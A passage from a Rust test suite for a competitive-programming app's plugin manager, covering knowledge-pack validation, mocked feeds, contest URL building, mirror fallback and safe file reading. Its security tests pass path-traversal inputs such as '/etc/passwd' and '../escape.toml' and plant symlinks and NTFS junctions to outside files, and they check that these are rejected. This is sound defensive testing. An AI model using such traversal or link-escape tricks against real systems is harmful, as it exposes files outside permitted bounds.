name = { zh = "CP-Algorithms", en = "CP-Algorithms" }
path = "cp-algo.kpack.tar.zst"
license = "CC-BY-SA-4.0"
upstream_repo = "https://github.com/cp-algorithms/cp-algorithms"
"#,
    )
    .unwrap();

    // Non-empty .kpack.tar.zst archive succeeds.
    std::fs::write(plugin_dir.join("cp-algo.kpack.tar.zst"), b"zstd-payload").unwrap();
    let report = crate::check_plugin_dir(&plugin_dir);
    assert!(report.ok, "check failed: {:?}", report.issues);

    let manifest = PluginManifest::from_file(&plugin_dir.join("manifest.toml")).unwrap();
    let packs = crate::load_knowledge_pack_from_dir(&plugin_dir, &manifest).unwrap();
    assert_eq!(packs.len(), 1);
    assert_eq!(
        packs[0].target_kind,
        crate::KnowledgePackTargetKind::KpackArchive
    );
    assert!(packs[0].meta.is_none());

    // Empty .kpack.tar.zst archive is rejected.
    std::fs::write(plugin_dir.join("cp-algo.kpack.tar.zst"), b"").unwrap();
    let err = crate::load_knowledge_pack_from_dir(&plugin_dir, &manifest).unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");

    // Oversized (> 64 MiB) .kpack.tar.zst archive is rejected (sparse file for instant test).
    let f = std::fs::File::create(plugin_dir.join("cp-algo.kpack.tar.zst")).unwrap();
    f.set_len(crate::MAX_KNOWLEDGE_PACK_BYTES + 1).unwrap();
    drop(f);
    let err = crate::load_knowledge_pack_from_dir(&plugin_dir, &manifest).unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");
    assert!(err.to_string().contains("64 MiB"));

    // Non-.kpack.tar.zst regular file is rejected.
    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "kpack-archive-plugin"
name = "Kpack Archive Plugin"
version = "1.0.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "bad-ext"
name = "Bad Ext"
path = "notes.zip"
"#,
    )
    .unwrap();
    std::fs::write(plugin_dir.join("notes.zip"), b"PK\x03\x04").unwrap();
    let bad_manifest = PluginManifest::from_file(&plugin_dir.join("manifest.toml")).unwrap();
    let err = crate::load_knowledge_pack_from_dir(&plugin_dir, &bad_manifest).unwrap_err();
    assert_eq!(err.code(), "INVALID_PACKAGE");
}

#[test]
fn board_index_group_and_short_title_are_validated() {
    use crate::info::{PluginBoardIndexResult, validate_board_index_result};
    let parse =
        |v: serde_json::Value| -> PluginBoardIndexResult { serde_json::from_value(v).unwrap() };

    let ok = parse(serde_json::json!({ "contests": [{
        "id": "icpc2026xi_an",
        "title": "第 51 届 ICPC 区域赛西安站",
        "group": ["ICPC", "ICPC 2026 (51st)"],
        "short_title": "西安站",
        // An old plugin's `category` is ignored, never an error.
        "category": "icpc"
    }]}));
    validate_board_index_result(&ok).unwrap();
    assert_eq!(ok.contests[0].group, vec!["ICPC", "ICPC 2026 (51st)"]);
    assert_eq!(ok.contests[0].short_title.as_deref(), Some("西安站"));

    for bad in [
        serde_json::json!({ "id": "a", "title": "A", "group": ["x", "y", "z"] }),
        serde_json::json!({ "id": "a", "title": "A", "group": ["ICPC", " "] }),
        serde_json::json!({ "id": "a", "title": "A", "short_title": "" }),
    ] {
        let res = parse(serde_json::json!({ "contests": [bad] }));
        assert!(validate_board_index_result(&res).is_err());
    }
}

#[test]
fn builtin_xcpc_official_end_to_end() {
    let data_dir = tempfile::tempdir().unwrap();
    let pm = PluginManager::new(data_dir.path());

    let loaded = pm.load_plugin("xcpc-official").unwrap();
    assert_eq!(loaded.info.origin, PluginOrigin::Builtin);
    assert!(loaded.info.enabled);
    assert!(!loaded.info.pending_trust);
    assert_eq!(
        loaded.info.manifest.provides(),
        vec![crate::InfoProvides::Feed]
    );

    let mock_http = Arc::new(MockHttpClient::new(|req| {
        if req.url == "https://chumeng.xyz/xcpc-workstation/feed/announcements.json" {
            return ok_json(
                r##"{
  "schema_version": 1,
  "feed_id": "announcements",
  "items": [
    {
      "id": "2026-12-03-welcome",
      "title": "欢迎订阅 XCPC Workstation 官方动态",
      "url": "https://chumeng.xyz/xcpc-workstation/",
      "author": "XCPC Workstation",
      "published_at": 1796256000,
      "summary": "官方公告与更新日志已内置",
      "content": "欢迎使用。",
      "content_format": "markdown",
      "tags": ["公告"]
    },
    {
      "id": "2026-11-01-old",
      "title": "旧公告",
      "url": "https://chumeng.xyz/xcpc-workstation/",
      "published_at": 1793491200,
      "content": "旧内容"
    }
  ]
}"##,
            );
        }
        if req.url == "https://chumeng.xyz/xcpc-workstation/feed/releases.json" {
            return ok_json(
                r####"{
  "schema_version": 1,
  "feed_id": "releases",
  "items": [
    {
      "id": "release-0.9.0-rc.0",
      "title": "XCPC Workstation v0.9.0-rc.0",
      "url": "https://github.com/lihaoze123/xcpc-workstation/releases/tag/v0.9.0-rc.0",
      "author": "XCPC Workstation",
      "published_at": 1796256001,
      "summary": "候选发布版",
      "content": "### 变更\n- 扩展管理收敛",
      "content_format": "markdown",
      "tags": ["预发布"]
    }
  ]
}"####,
            );
        }
        panic!("unexpected URL: {}", req.url);
    }));
    let creds = Arc::new(MemoryCredentialStore::new());

    // Fetch announcements with `since` filtering out the older entry.
    let ann_ctx = crate::InfoFeedFetchContext {
        feed_id: "announcements".to_string(),
        since: Some(1_796_000_000),
    };
    let ann_res = pm
        .fetch_info_feed_with_host("xcpc-official", &ann_ctx, mock_http.clone(), creds.clone())
        .unwrap();
    assert_eq!(ann_res.items.len(), 1);
    assert_eq!(ann_res.items[0].id, "2026-12-03-welcome");
    assert_eq!(ann_res.items[0].content_format.as_deref(), Some("markdown"));
    assert_eq!(ann_res.items[0].tags, vec!["公告"]);

    // Fetch releases without `since`.
    let rel_ctx = crate::InfoFeedFetchContext {
        feed_id: "releases".to_string(),
        since: None,
    };
    let rel_res = pm
        .fetch_info_feed_with_host("xcpc-official", &rel_ctx, mock_http.clone(), creds.clone())
        .unwrap();
    assert_eq!(rel_res.items.len(), 1);
    assert_eq!(rel_res.items[0].id, "release-0.9.0-rc.0");
    assert_eq!(rel_res.items[0].tags, vec!["预发布"]);

    // Unknown feedId returns an error.
    let bad_ctx = crate::InfoFeedFetchContext {
        feed_id: "unknown".to_string(),
        since: None,
    };
    assert!(
        pm.fetch_info_feed_with_host("xcpc-official", &bad_ctx, mock_http, creds)
            .is_err()
    );
}

#[test]
fn builtin_codeforces_and_atcoder_build_contest_problem_url() {
    let dir = tempfile::TempDir::new().unwrap();
    let pm = PluginManager::new(dir.path());
    let http: Arc<dyn crate::HttpClient> = Arc::new(MockHttpClient::new(|_| ok_json("{}")));
    let creds: Arc<dyn CredentialStore> = Arc::new(MemoryCredentialStore::new());

    // Codeforces contest & gym
    let cf = pm.load_plugin("codeforces").unwrap();
    let cf_ctx = HostContext {
        manifest: cf.info.manifest.clone(),
        http_client: Arc::clone(&http),
        credentials: Arc::clone(&creds),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let cf_client = OjPluginClient::new(&cf.entry_source, &cf_ctx);
    assert!(cf_client.supports("buildContestProblemUrl").unwrap());
    assert_eq!(
        cf_client
            .build_contest_problem_url("https://codeforces.com/gym/105000", "a")
            .unwrap()
            .as_deref(),
        Some("https://codeforces.com/gym/105000/problem/A")
    );
    assert_eq!(
        cf_client
            .build_contest_problem_url("https://codeforces.com/contest/1999/standings", "C1")
            .unwrap()
            .as_deref(),
        Some("https://codeforces.com/contest/1999/problem/C1")
    );
    assert_eq!(
        cf_client
            .build_contest_problem_url("https://atcoder.jp/contests/abc350", "A")
            .unwrap(),
        None
    );

    // AtCoder regular & hyphenated contests
    let at = pm.load_plugin("atcoder").unwrap();
    let at_ctx = HostContext {
        manifest: at.info.manifest.clone(),
        http_client: Arc::clone(&http),
        credentials: Arc::clone(&creds),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let at_client = OjPluginClient::new(&at.entry_source, &at_ctx);
    assert!(at_client.supports("buildContestProblemUrl").unwrap());
    assert_eq!(
        at_client
            .build_contest_problem_url("https://atcoder.jp/contests/abc350", "A")
            .unwrap()
            .as_deref(),
        Some("https://atcoder.jp/contests/abc350/tasks/abc350_a")
    );
    assert_eq!(
        at_client
            .build_contest_problem_url(
                "https://atcoder.jp/contests/code-festival-2017-quala/tasks",
                "B"
            )
            .unwrap()
            .as_deref(),
        Some(
            "https://atcoder.jp/contests/code-festival-2017-quala/tasks/code_festival_2017_quala_b"
        )
    );
    assert_eq!(
        at_client
            .build_contest_problem_url("https://codeforces.com/contest/1999", "A")
            .unwrap(),
        None
    );
}

#[test]
fn official_repo_mirror_fallback_and_preference_order() {
    let dir = tempfile::TempDir::new().unwrap();
    let pm = PluginManager::new(dir.path());

    // Default mirror config is populated.
    let initial = pm.get_official_repo_mirror().unwrap();
    assert!(!initial.prefer_mirror);
    assert!(initial.effective_mirror_url.is_some());

    // Configure custom mirror prefix.
    let custom = pm
        .set_official_repo_mirror(Some("https://mirror.example.cn/".to_string()), false)
        .unwrap();
    assert_eq!(
        custom.effective_mirror_url.as_deref(),
        Some("https://mirror.example.cn/")
    );
    assert!(!custom.prefer_mirror);

    // 1. Primary fails (HTTP 502) -> automatically falls back to mirror.
    let seen_urls = Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
    let seen_clone = Arc::clone(&seen_urls);
    let http_fallback = MockHttpClient::new(move |req| {
        seen_clone.lock().unwrap().push(req.url.clone());
        if req.url.starts_with("https://mirror.example.cn/") {
            Ok(HttpResponse {
                status: 200,
                headers: BTreeMap::new(),
                body: r#"{"name":"XCPC Official","plugins":[]}"#.to_string(),
                body_base64: None,
            })
        } else {
            Ok(HttpResponse {
                status: 502,
                headers: BTreeMap::new(),
                body: "Bad Gateway".to_string(),
                body_base64: None,
            })
        }
    });
    let cat = pm
        .fetch_repo_catalog(crate::OFFICIAL_PLUGIN_REPO_URL, &http_fallback)
        .unwrap();
    assert_eq!(cat.name, "XCPC Official");
    let attempts = seen_urls.lock().unwrap().clone();
    assert_eq!(attempts.len(), 2);
    assert_eq!(attempts[0], crate::OFFICIAL_PLUGIN_REPO_URL);
    assert_eq!(
        attempts[1],
        format!(
            "https://mirror.example.cn/{}",
            crate::OFFICIAL_PLUGIN_REPO_URL
        )
    );

    // 2. With prefer_mirror = true: mirror is tried first, falls back to primary on failure.
    pm.set_official_repo_mirror(Some("https://mirror.example.cn/".to_string()), true)
        .unwrap();
    let seen_urls2 = Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
    let seen_clone2 = Arc::clone(&seen_urls2);
    let http_mirror_first = MockHttpClient::new(move |req| {
        seen_clone2.lock().unwrap().push(req.url.clone());
        if req.url == crate::OFFICIAL_PLUGIN_REPO_URL {
            Ok(HttpResponse {
                status: 200,
                headers: BTreeMap::new(),
                body: r#"{"name":"XCPC Official","plugins":[]}"#.to_string(),
                body_base64: None,
            })
        } else {
            Ok(HttpResponse {
                status: 503,
                headers: BTreeMap::new(),
                body: "Unavailable".to_string(),
                body_base64: None,
            })
        }
    });
    let cat2 = pm
        .fetch_repo_catalog(crate::OFFICIAL_PLUGIN_REPO_URL, &http_mirror_first)
        .unwrap();
    assert_eq!(cat2.name, "XCPC Official");
    let attempts2 = seen_urls2.lock().unwrap().clone();
    assert_eq!(attempts2.len(), 2);
    assert_eq!(
        attempts2[0],
        format!(
            "https://mirror.example.cn/{}",
            crate::OFFICIAL_PLUGIN_REPO_URL
        )
    );
    assert_eq!(attempts2[1], crate::OFFICIAL_PLUGIN_REPO_URL);

    // 3. Adding/removing another repo preserves mirror settings.
    pm.add_repo("https://community.example.org/index.json", None)
        .unwrap();
    let after = pm.get_official_repo_mirror().unwrap();
    assert_eq!(
        after.mirror_url.as_deref(),
        Some("https://mirror.example.cn/")
    );
    assert!(after.prefer_mirror);
}

#[test]
fn safe_fs_read_plugin_text_file_safe_security_and_limits() {
    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();

    // Create valid files with mixed-case extensions and a subdirectory named like a `.toml` file.
    std::fs::write(root.join("ok.TOML"), "hello = \"world\"\n").unwrap();
    std::fs::write(root.join("ok.JSON"), "{\"ok\":true}\n").unwrap();
    std::fs::write(root.join("notes.txt"), "plain text").unwrap();
    std::fs::create_dir_all(root.join("not_a_file.toml")).unwrap();

    // 1. Path traversal / ZipSlip rejection.
    for bad in ["", "   ", "/etc/passwd", "sub\\file.toml", "../escape.toml"] {
        let err = crate::safe_fs::read_plugin_text_file_safe(root, bad, "entry", &[".toml"], None)
            .unwrap_err();
        assert!(
            matches!(err, PluginError::ZipSlip(_)),
            "expected ZipSlip for {bad:?}, got {err:?}"
        );
    }

    // 2. Case-insensitive extension acceptance and exact single/dual error wording.
    assert_eq!(
        crate::safe_fs::read_plugin_text_file_safe(root, "ok.TOML", "entry", &[".toml"], None)
            .unwrap(),
        "hello = \"world\"\n"
    );
    assert_eq!(
        crate::safe_fs::read_plugin_text_file_safe(
            root,
            "ok.JSON",
            "entry",
            &[".toml", ".json"],
            None,
        )
        .unwrap(),
        "{\"ok\":true}\n"
    );

    let err_single = crate::safe_fs::read_plugin_text_file_safe(
        root,
        "notes.txt",
        "skill_trees[].entry",
        &[".toml"],
        None,
    )
    .unwrap_err();
    match err_single {
        PluginError::InvalidPackage(msg) => {
            assert_eq!(msg, "skill_trees[].entry 'notes.txt' must be a .toml file");
        }
        other => panic!("expected InvalidPackage, got {other:?}"),
    }

    let err_dual = crate::safe_fs::read_plugin_text_file_safe(
        root,
        "notes.txt",
        "nav_packs[].entry",
        &[".toml", ".json"],
        None,
    )
    .unwrap_err();
    match err_dual {
        PluginError::InvalidPackage(msg) => {
            assert_eq!(
                msg,
                "nav_packs[].entry 'notes.txt' must be a .toml or .json file"
            );
        }
        other => panic!("expected InvalidPackage, got {other:?}"),
    }

    // 3. Non-regular file (directory) rejection.
    let err_dir = crate::safe_fs::read_plugin_text_file_safe(
        root,
        "not_a_file.toml",
        "entry",
        &[".toml"],
        None,
    )
    .unwrap_err();
    match err_dir {
        PluginError::InvalidPackage(msg) => {
            assert!(msg.contains("is not a regular file"), "unexpected: {msg}");
        }
        other => panic!("expected InvalidPackage for directory, got {other:?}"),
    }

    // 4. Optional max_bytes enforcement: Some(limit) vs None.
    let payload = "a".repeat(64);
    std::fs::write(root.join("sized.toml"), &payload).unwrap();
    assert_eq!(
        crate::safe_fs::read_plugin_text_file_safe(
            root,
            "sized.toml",
            "entry",
            &[".toml"],
            Some(64),
        )
        .unwrap(),
        payload
    );
    let err_size = crate::safe_fs::read_plugin_text_file_safe(
        root,
        "sized.toml",
        "entry",
        &[".toml"],
        Some(63),
    )
    .unwrap_err();
    match err_size {
        PluginError::InvalidPackage(msg) => {
            assert!(
                msg.contains("size (64 bytes) exceeds limit (63 bytes)"),
                "unexpected: {msg}"
            );
        }
        other => panic!("expected InvalidPackage for size limit, got {other:?}"),
    }
    assert_eq!(
        crate::safe_fs::read_plugin_text_file_safe(root, "sized.toml", "entry", &[".toml"], None)
            .unwrap(),
        payload
    );

    // 5. Component-wise symlink rejection (both leaf file and parent directory).
    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;

        let outside = tempfile::TempDir::new().unwrap();
        let outside_file = outside.path().join("secret.toml");
        std::fs::write(&outside_file, "secret = true\n").unwrap();

        symlink(&outside_file, root.join("link_file.toml")).unwrap();
        let err_leaf = crate::safe_fs::read_plugin_text_file_safe(
            root,
            "link_file.toml",
            "entry",
            &[".toml"],
            None,
        )
        .unwrap_err();
        assert!(
            matches!(err_leaf, PluginError::SymlinkEscape(_)),
            "expected SymlinkEscape for symlinked file, got {err_leaf:?}"
        );

        symlink(outside.path(), root.join("link_dir")).unwrap();
        let err_parent = crate::safe_fs::read_plugin_text_file_safe(
            root,
            "link_dir/secret.toml",
            "entry",
            &[".toml"],
            None,
        )
        .unwrap_err();
        assert!(
            matches!(err_parent, PluginError::SymlinkEscape(_)),
            "expected SymlinkEscape for symlinked parent dir, got {err_parent:?}"
        );
    }
}

#[test]
fn safe_fs_callers_in_info_and_manager_preserve_security_and_limits() {
    use crate::{
        MAX_DECLARATIVE_FEED_BYTES, load_declarative_feed_file, load_nav_pack_file,
        load_training_pack_from_dir, validate_plugin_package_limits,
    };

    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();

    // --- info.rs callers: load_nav_pack_file & load_declarative_feed_file ---
    std::fs::write(root.join("bad.txt"), "nope").unwrap();
    std::fs::create_dir_all(root.join("dir.toml")).unwrap();

    assert!(matches!(
        load_nav_pack_file(root, "../escape.toml"),
        Err(PluginError::ZipSlip(_))
    ));
    match load_nav_pack_file(root, "bad.txt") {
        Err(PluginError::InvalidPackage(msg)) => {
            assert_eq!(
                msg,
                "nav_packs[].entry 'bad.txt' must be a .toml or .json file"
            );
        }
        other => panic!("expected InvalidPackage, got {other:?}"),
    }
    match load_nav_pack_file(root, "dir.toml") {
        Err(PluginError::InvalidPackage(msg)) => {
            assert!(msg.contains("is not a regular file"), "unexpected: {msg}");
        }
        other => panic!("expected InvalidPackage for directory, got {other:?}"),
    }

    let oversized_feed = " ".repeat(MAX_DECLARATIVE_FEED_BYTES + 1);
    std::fs::write(root.join("huge_feed.json"), oversized_feed).unwrap();
    match load_declarative_feed_file(root, "huge_feed.json") {
        Err(PluginError::InvalidPackage(msg)) => {
            assert!(msg.contains("exceeds limit"), "unexpected: {msg}");
        }
        other => panic!("expected InvalidPackage for oversized feed, got {other:?}"),
    }

    // --- manager.rs callers: load_training_pack_from_dir & validate_plugin_package_limits ---
    let make_manifest = |entry: &str| -> PluginManifest {
        toml::from_str(&format!(
            r#"
id = "tp-safe-fs"
name = "TP Safe FS"
version = "0.1.0"
capabilities = ["training_pack"]

[[skill_trees]]
id = "tree-1"
name = "Tree 1"
mode = "preset"
entry = "{entry}"
"#
        ))
        .unwrap()
    };

    // Traversal rejected by both manager callers.
    let traversal_manifest = make_manifest("../escape.toml");
    assert!(matches!(
        load_training_pack_from_dir(root, &traversal_manifest),
        Err(PluginError::ZipSlip(_))
    ));
    assert!(matches!(
        validate_plugin_package_limits(root, &traversal_manifest),
        Err(PluginError::ZipSlip(_))
    ));

    // Disallowed extension (.json) rejected with exact `.toml` wording by both manager callers.
    std::fs::write(root.join("tree.json"), "{}").unwrap();
    let json_manifest = make_manifest("tree.json");
    for res in [
        load_training_pack_from_dir(root, &json_manifest).map(|_| ()),
        validate_plugin_package_limits(root, &json_manifest),
    ] {
        match res {
            Err(PluginError::InvalidPackage(msg)) => {
                assert_eq!(msg, "skill_trees[].entry 'tree.json' must be a .toml file");
            }
            other => panic!("expected InvalidPackage, got {other:?}"),
        }
    }

    // Non-regular file rejected by both manager callers.
    let dir_manifest = make_manifest("dir.toml");
    for res in [
        load_training_pack_from_dir(root, &dir_manifest).map(|_| ()),
        validate_plugin_package_limits(root, &dir_manifest),
    ] {
        match res {
            Err(PluginError::InvalidPackage(msg)) => {
                assert!(msg.contains("is not a regular file"), "unexpected: {msg}");
            }
            other => panic!("expected InvalidPackage for directory, got {other:?}"),
        }
    }

    // Symlink rejected across both info.rs and manager.rs callers.
    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;

        let outside = tempfile::TempDir::new().unwrap();
        let outside_toml = outside.path().join("ext.toml");
        std::fs::write(&outside_toml, "id = 'x'\n").unwrap();
        symlink(&outside_toml, root.join("sym.toml")).unwrap();

        assert!(matches!(
            load_nav_pack_file(root, "sym.toml"),
            Err(PluginError::SymlinkEscape(_))
        ));
        let sym_manifest = make_manifest("sym.toml");
        assert!(matches!(
            load_training_pack_from_dir(root, &sym_manifest),
            Err(PluginError::SymlinkEscape(_))
        ));
        assert!(matches!(
            validate_plugin_package_limits(root, &sym_manifest),
            Err(PluginError::SymlinkEscape(_))
        ));
    }
}

#[cfg(unix)]
#[test]
fn knowledge_pack_docs_dir_canonical_containment_rejects_escaped_parent_symlink() {
    use std::os::unix::fs::symlink;

    let tmp = tempfile::TempDir::new().unwrap();
    let outside = tempfile::TempDir::new().unwrap();
    let outside_docs = outside.path().join("docs");
    std::fs::create_dir_all(&outside_docs).unwrap();
    std::fs::write(outside_docs.join("secret.md"), "# Secret\n").unwrap();

    let plugin_dir = tmp.path().join("kp-docs-escape");
    let pack_dir = plugin_dir.join("pack");
    std::fs::create_dir_all(&pack_dir).unwrap();
    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "kp-docs-escape"
name = "KP Docs Escape"
version = "0.1.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "pack-1"
name = "Pack 1"
path = "pack"
"#,
    )
    .unwrap();
    // `.git` is skipped by `dir_size_checked`, so `docs_dir = ".git/docs"` exercises the
    // canonical containment check on `docs_candidate` directly.
    std::fs::write(
        pack_dir.join("pack.toml"),
        r#"pack_id = "pack-1"
name = "Pack 1"
version = "0.1.0"
license = "MIT"
docs_dir = ".git/docs"
"#,
    )
    .unwrap();
    symlink(outside.path(), pack_dir.join(".git")).unwrap();

    let manifest = PluginManifest::from_file(&plugin_dir.join("manifest.toml")).unwrap();
    let err = crate::load_knowledge_pack_from_dir(&plugin_dir, &manifest).unwrap_err();
    assert!(
        matches!(err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape when docs_dir canonicalizes outside pack dir, got {err:?}"
    );
}

#[cfg(windows)]
#[test]
fn windows_ntfs_junction_rejected_by_copy_dir_recursive() {
    let data_dir = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(outside.path().join("secret.txt"), "host-secret").unwrap();

    // 1. External NTFS junction inside a plugin source directory must be rejected without copying.
    let src_root = tempfile::tempdir().unwrap();
    let src_dir = src_root.path().join("junction-copy-plugin");
    std::fs::create_dir_all(&src_dir).unwrap();
    std::fs::write(
        src_dir.join("manifest.toml"),
        r#"id = "junction-copy-plugin"
name = "Junction Copy Plugin"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    std::fs::write(
        src_dir.join("index.js"),
        "module.exports = { runTool() { return { blocks: [] }; } };",
    )
    .unwrap();
    junction::create(outside.path(), src_dir.join("ext-link")).unwrap();

    let mgr = PluginManager::new(data_dir.path());
    let copy_dest = tempfile::tempdir().unwrap();
    let direct_err = crate::safe_fs::copy_dir_recursive(&src_dir, copy_dest.path()).unwrap_err();
    assert!(
        matches!(direct_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape directly from copy_dir_recursive for external junction, got {direct_err:?}"
    );
    assert!(!copy_dest.path().join("ext-link").exists());

    let err = mgr.install_from_dir(&src_dir).unwrap_err();
    assert!(
        matches!(err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for external junction in install_from_dir, got {err:?}"
    );
    assert!(!mgr.plugins_dir().join("junction-copy-plugin").exists());

    // 2. Cyclic NTFS junction inside a plugin source directory must fail closed without recursing.
    let cyclic_root = tempfile::tempdir().unwrap();
    let cyclic_dir = cyclic_root.path().join("junction-cyclic-plugin");
    std::fs::create_dir_all(&cyclic_dir).unwrap();
    std::fs::write(
        cyclic_dir.join("manifest.toml"),
        r#"id = "junction-cyclic-plugin"
name = "Junction Cyclic Plugin"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    std::fs::write(
        cyclic_dir.join("index.js"),
        "module.exports = { runTool() { return { blocks: [] }; } };",
    )
    .unwrap();
    junction::create(&cyclic_dir, cyclic_dir.join("loop-back")).unwrap();

    let cyclic_dest = tempfile::tempdir().unwrap();
    let cyclic_direct_err =
        crate::safe_fs::copy_dir_recursive(&cyclic_dir, cyclic_dest.path()).unwrap_err();
    assert!(
        matches!(cyclic_direct_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape directly from copy_dir_recursive for cyclic junction, got {cyclic_direct_err:?}"
    );

    let cyclic_err = mgr.install_from_dir(&cyclic_dir).unwrap_err();
    assert!(
        matches!(cyclic_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for cyclic junction in install_from_dir, got {cyclic_err:?}"
    );
}

#[cfg(windows)]
#[test]
fn windows_ntfs_junction_rejected_by_validate_plugin_package_limits() {
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(outside.path().join("font.ttf"), b"fake-font").unwrap();

    // 1. Junction inside plugin root rejected by walk_dir_size_checked.
    let plugin_root = tempfile::tempdir().unwrap();
    let manifest: PluginManifest = toml::from_str(
        r#"id = "junction-limits-plugin"
name = "Junction Limits Plugin"
version = "0.1.0"
entry = "index.js"
capabilities = ["tool"]
"#,
    )
    .unwrap();
    std::fs::write(plugin_root.path().join("index.js"), "module.exports = {};").unwrap();
    junction::create(outside.path(), plugin_root.path().join("linked-sub")).unwrap();

    let err = crate::validate_plugin_package_limits(plugin_root.path(), &manifest).unwrap_err();
    assert!(
        matches!(err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for inner junction in validate_plugin_package_limits, got {err:?}"
    );

    // 2. Junction directly at a declared font_dirs entry rejected.
    let font_plugin_root = tempfile::tempdir().unwrap();
    let font_manifest: PluginManifest = toml::from_str(
        r#"id = "junction-font-plugin"
name = "Junction Font Plugin"
version = "0.1.0"
capabilities = ["template"]
font_dirs = ["fonts"]

[[templates]]
id = "t1"
name = "T1"
entry = "template.typ"
"#,
    )
    .unwrap();
    std::fs::write(font_plugin_root.path().join("template.typ"), "= Demo\n").unwrap();
    junction::create(outside.path(), font_plugin_root.path().join("fonts")).unwrap();

    let font_err =
        crate::validate_plugin_package_limits(font_plugin_root.path(), &font_manifest).unwrap_err();
    assert!(
        matches!(font_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for font_dirs junction, got {font_err:?}"
    );

    // 3. Nested junction inside a regular font_dirs directory rejected by check_font_dir_sizes.
    let nested_font_root = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(nested_font_root.path().join("fonts")).unwrap();
    std::fs::write(nested_font_root.path().join("template.typ"), "= Demo\n").unwrap();
    junction::create(
        outside.path(),
        nested_font_root.path().join("fonts").join("nested"),
    )
    .unwrap();

    let nested_err =
        crate::validate_plugin_package_limits(nested_font_root.path(), &font_manifest).unwrap_err();
    assert!(
        matches!(nested_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for nested junction in check_font_dir_sizes, got {nested_err:?}"
    );
}

#[cfg(windows)]
#[test]
fn windows_ntfs_junction_rejected_by_collect_template_pack_files() {
    let tmp = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    std::fs::write(outside.path().join("secret.txt"), "host-secret").unwrap();

    let plugin_dir = tmp.path().join("junction-pack-plugin");
    std::fs::create_dir_all(&plugin_dir).unwrap();
    std::fs::write(
        plugin_dir.join("manifest.toml"),
        r#"id = "junction-pack-plugin"
name = "Junction Pack Plugin"
version = "0.1.0"
capabilities = ["template"]

[[templates]]
id = "t1"
name = "T1"
entry = "template.typ"
"#,
    )
    .unwrap();
    std::fs::write(plugin_dir.join("template.typ"), "= Demo\n").unwrap();
    junction::create(outside.path(), plugin_dir.join("assets")).unwrap();

    let mut collected = Vec::new();
    let direct_err =
        crate::dx::collect_template_pack_files(&plugin_dir, &plugin_dir, &mut collected)
            .unwrap_err();
    assert!(
        matches!(direct_err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape directly from collect_template_pack_files, got {direct_err:?}"
    );

    let out_zip = tmp.path().join("out.zip");
    let err = crate::pack_plugin_dir(&plugin_dir, Some(&out_zip)).unwrap_err();
    assert!(
        matches!(err, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape from pack_plugin_dir, got {err:?}"
    );
    assert!(!out_zip.exists());
}

#[cfg(windows)]
#[test]
fn windows_ntfs_junction_rejected_by_load_knowledge_pack_from_dir() {
    let outside = tempfile::tempdir().unwrap();
    let outside_docs = outside.path().join("docs");
    std::fs::create_dir_all(&outside_docs).unwrap();
    std::fs::write(outside_docs.join("secret.md"), "# Secret\n").unwrap();
    std::fs::write(
        outside.path().join("pack.toml"),
        r#"pack_id = "ext-pack"
name = "Ext Pack"
version = "0.1.0"
license = "MIT"
docs_dir = "docs"
"#,
    )
    .unwrap();

    let manifest: PluginManifest = toml::from_str(
        r#"id = "junction-kp-plugin"
name = "Junction KP Plugin"
version = "0.1.0"
capabilities = ["knowledge_pack"]

[[knowledge_packs]]
id = "pack-1"
name = "Pack 1"
path = "pack"
"#,
    )
    .unwrap();

    // 1. Junction at knowledge_packs[].path.
    let kp_root_1 = tempfile::tempdir().unwrap();
    junction::create(outside.path(), kp_root_1.path().join("pack")).unwrap();
    let err_path = crate::load_knowledge_pack_from_dir(kp_root_1.path(), &manifest).unwrap_err();
    assert!(
        matches!(err_path, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for junction at kp.path, got {err_path:?}"
    );

    // 2. Junction at docs_dir (or nested dir) inside the knowledge pack directory.
    let kp_root_2 = tempfile::tempdir().unwrap();
    let pack_dir_2 = kp_root_2.path().join("pack");
    std::fs::create_dir_all(&pack_dir_2).unwrap();
    std::fs::write(
        pack_dir_2.join("pack.toml"),
        r#"pack_id = "pack-1"
name = "Pack 1"
version = "0.1.0"
license = "MIT"
docs_dir = "docs"
"#,
    )
    .unwrap();
    junction::create(&outside_docs, pack_dir_2.join("docs")).unwrap();
    let err_docs = crate::load_knowledge_pack_from_dir(kp_root_2.path(), &manifest).unwrap_err();
    assert!(
        matches!(err_docs, PluginError::SymlinkEscape(_)),
        "expected SymlinkEscape for junction at docs_dir, got {err_docs:?}"
    );

    // 3. docs_dir canonicalizing outside pack root via a skipped `.git` junction parent.
    let kp_root_3 = tempfile::tempdir().unwrap();
    let pack_dir_3 = kp_root_3.path().join("pack");
    std::fs::create_dir_all(&pack_dir_3).unwrap();
    std::fs::write(
        pack_dir_3.join("pack.toml"),
